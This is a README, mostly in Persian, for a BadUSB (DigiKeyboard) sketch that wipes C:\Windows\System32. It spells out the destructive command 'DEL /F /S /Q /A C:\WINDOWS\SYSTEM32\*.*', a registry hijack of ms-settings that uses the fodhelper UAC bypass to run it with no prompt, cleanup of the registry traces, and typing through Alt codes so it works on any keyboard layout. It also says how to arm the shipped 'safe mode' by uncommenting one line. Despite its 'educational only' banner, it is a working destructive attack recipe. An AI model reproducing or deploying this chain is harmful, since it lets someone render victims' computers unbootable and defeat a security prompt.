# DeleteSystem32_AnyLanguage_NoUAC.ino

> ⛔ **DESTRUCTIVE — EDUCATIONAL USE ONLY. TEST ON A VM.**
> Deletes `C:\Windows\System32` files with **NO UAC prompt** (fodhelper bypass).
> Works on **any** keyboard language via Alt+Numpad ASCII codes.
> Windows will not boot afterwards.

نسخه‌ی بدون UAC و مستقل از زبان — با **fodhelper bypass** + Alt Code فایل‌های System32 را پاک می‌کند.

---

## 🎯 کاری که انجام می‌دهد

1. `REG ADD` (Alt Code) → hijack `ms-settings` → `CMD /C DEL /F /S /Q /A C:\WINDOWS\SYSTEM32\*.*`
2. `REG ADD` → `DelegateExecute` خالی
3. `FODHELPER.EXE` → auto-elevate → **del بدون هیچ تأییدی اجرا می‌شود**
4. `REG DELETE` → پاک‌سازی

---

## 🌍 ویژگی‌ها

| مورد | توضیح |
|------|--------|
| **زبان کیبورد** | همه‌ی زبان‌ها — Alt+Numpad ASCII |
| **NumLock** | باید روشن باشد |
| **سرعت** | ~۱ دقیقه برای کل پروسه (تایپ طولانی با Alt Code) |

---

## 🛡️ وضعیت اجرا (SAFE MODE)

این نسخه در حالت **ایمن** است — `FODHELPER.EXE` اجرا نمی‌شود و payload فعال نمی‌گردد.

### برای فعال‌سازی واقعی

کامنت `//` بالای `runDlg("FODHELPER.EXE")` را بردار و دوباره فلش کن — **بدون هیچ تأیید UAC** پاک‌سازی شروع می‌شود.

---

## 📚 فایل‌های مرتبط

- `DeleteSystem32_AnyLanguage/` — نسخه‌ی عادی (UAC دستی + Enter کامنت)
- `DeleteSystem32_NoUAC/` — نسخه‌ی انگلیسی بدون UAC
- `DIGIKEYBOARD_GUIDE.md` — راهنمای کامل DigiKeyboard

---

**فقط برای آموزش — استفاده‌ی غیرمجاز غیرقانونی است**
